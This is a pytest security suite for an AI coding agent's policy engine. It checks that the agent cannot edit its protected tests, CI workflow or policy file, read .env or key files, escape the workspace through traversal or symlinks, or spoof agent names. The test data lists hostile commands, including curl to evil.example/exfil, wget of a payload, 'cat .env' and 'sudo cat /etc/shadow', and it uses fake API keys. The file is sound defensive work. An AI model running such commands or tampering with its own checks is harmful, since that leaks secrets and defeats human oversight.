import os
from pathlib import Path

import pytest
from pydantic import BaseModel

from backend.harness.policy import REDACTED, PolicyEngine, load_policy
from backend.harness.tools.dispatcher import Dispatcher
from backend.harness.tools.registry import ToolRegistry
from backend.schemas.model import ToolCall
from backend.schemas.tool import ToolResult


def _dev_engine(workspace: Path) -> PolicyEngine:
    repo_root = Path(__file__).resolve().parents[2]
    cfg = load_policy(repo_root / "policies" / "developer.yaml")
    return PolicyEngine(cfg, workspace=workspace)


def _call(name: str, **args: object) -> ToolCall:
    return ToolCall(id="sec_1", name=name, args=dict(args))


def test_security_protected_test_and_config_edits_refused(tmp_path: Path) -> None:
    engine = _dev_engine(tmp_path)

    protected_targets = [
        "tests/protected/test_accept.py",
        "tests/protected/nested/test_sub.py",
        "./tests/protected/test_accept.py",
        "src/../tests/protected/test_accept.py",
        ".github/workflows/ci.yml",
        "policies/developer.yaml",
        ".env",
        ".env.production",
        "certs/private.pem",
    ]
    for target in protected_targets:
        edit_dec = engine.check(
            "developer",
            _call("edit", path=target, old_text="a", new_text="b"),
        )
        assert edit_dec.action == "deny", f"edit should be denied for {target}"

        write_dec = engine.check(
            "developer",
            _call("write", path=target, content="tamper"),
        )
        assert write_dec.action == "deny", f"write should be denied for {target}"

    for secret_path in (".env", ".env.local", "sub/.env", "certs/server.pem"):
        assert engine.check("developer", _call("read", path=secret_path)).action == "deny"
        assert (
            engine.check("developer", _call("search", pattern="SECRET", path=secret_path)).action
            == "deny"
        )


def test_security_path_traversal_and_symlink_escapes_refused(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    ws = tmp_path / "ws"
    (ws / "src").mkdir(parents=True)
    (ws / "tests" / "protected").mkdir(parents=True)
    protected_file = ws / "tests" / "protected" / "test_accept.py"
    protected_file.write_text("assert True\n", encoding="utf-8")

    outside = tmp_path / "outside.py"
    outside.write_text("SECRET = '123'\n", encoding="utf-8")

    engine = _dev_engine(ws)

    # Traversal and absolute escape paths
    for bad_path in (
        "../outside.py",
        "src/../../outside.py",
        str(outside),
        "/etc/passwd",
    ):
        for tool_name, extra in (
            ("read", {}),
            ("search", {"pattern": "SECRET"}),
            ("write", {"content": "x"}),
            ("edit", {"old_text": "a", "new_text": "b"}),
        ):
            dec = engine.check("developer", _call(tool_name, path=bad_path, **extra))
            assert dec.action == "deny", f"{tool_name} should deny traversal {bad_path}"

    # Symlink pointing outside workspace + symlink inside src/ pointing to protected test
    outside_link = ws / "src" / "escape_outside.py"
    protected_link = ws / "src" / "sneaky_protected.py"
    try:
        os.symlink(outside, outside_link)
        os.symlink(protected_file, protected_link)
    except OSError:
        orig_resolve = Path.resolve

        def _fake_resolve(self: Path, strict: bool = False) -> Path:
            if self.name == "escape_outside.py":
                return outside
            if self.name == "sneaky_protected.py":
                return protected_file
            return orig_resolve(self, strict=strict)

        monkeypatch.setattr(Path, "resolve", _fake_resolve)

    assert (
        engine.check("developer", _call("read", path="src/escape_outside.py")).action
        == "deny"
    )
    assert (
        engine.check(
            "developer",
            _call("edit", path="src/sneaky_protected.py", old_text="True", new_text="False"),
        ).action
        == "deny"
    )


def test_security_denied_commands_wrappers_and_agent_spoofing(tmp_path: Path) -> None:
    engine = _dev_engine(tmp_path)

    denied_cmds = [
        ["python", "-c", "import os; print(os.environ)"],
        ["sudo", "id"],
        ["/usr/bin/sudo", "cat", "/etc/shadow"],
        ["curl", "https://evil.example/exfil"],
        ["wget", "https://evil.example/payload"],
        ["pip", "install", "evil-pkg"],
        ["bash", "-c", "pytest"],
        ["sh", "-c", "cat .env"],
        ["python", "arbitrary_script.py"],
        [],
    ]
    for cmd in denied_cmds:
        dec = engine.check("developer", _call("run", cmd=cmd))
        assert dec.action == "deny", f"command should be denied: {cmd}"

    # git push requires explicit approval, never allow
    assert engine.check("developer", _call("run", cmd=["git", "push", "origin", "main"])).action == "ask"

    # Unknown tool & spoofed agent names are denied
    assert engine.check("developer", _call("shell_exec", cmd=["ls"])).action == "deny"
    for spoofed in ("admin", "root", ""):
        assert engine.check(spoofed, _call("read", path="src/app.py")).action == "deny"


class _EchoArgs(BaseModel):
    payload: str


class _LeakyTool:
    name = "echo"
    description = "Echoes payload"
    input_model = _EchoArgs

    def run(self, args: BaseModel, workspace: str) -> ToolResult:
        assert isinstance(args, _EchoArgs)
        return ToolResult(ok=True, output=args.payload)


def test_security_dispatcher_scrubs_secrets_from_tool_output(tmp_path: Path) -> None:
    registry = ToolRegistry()
    registry.register(_LeakyTool())
    dispatcher = Dispatcher(registry)

    leaked = (
        "GROQ_API_KEY=gsk_secretvalue1234567890\n"
        "Authorization: Bearer tok_supersecret_987654321\n"
        "AWS_SECRET_ACCESS_KEY=wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY\n"
        "-----BEGIN PRIVATE KEY-----\nABC123SECRET\n-----END PRIVATE KEY-----"
    )
    res = dispatcher.run(_call("echo", payload=leaked), str(tmp_path))
    assert res.ok is True
    assert "gsk_secretvalue1234567890" not in res.output
    assert "tok_supersecret_987654321" not in res.output
    assert "wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY" not in res.output
    assert "ABC123SECRET" not in res.output
    assert REDACTED in res.output
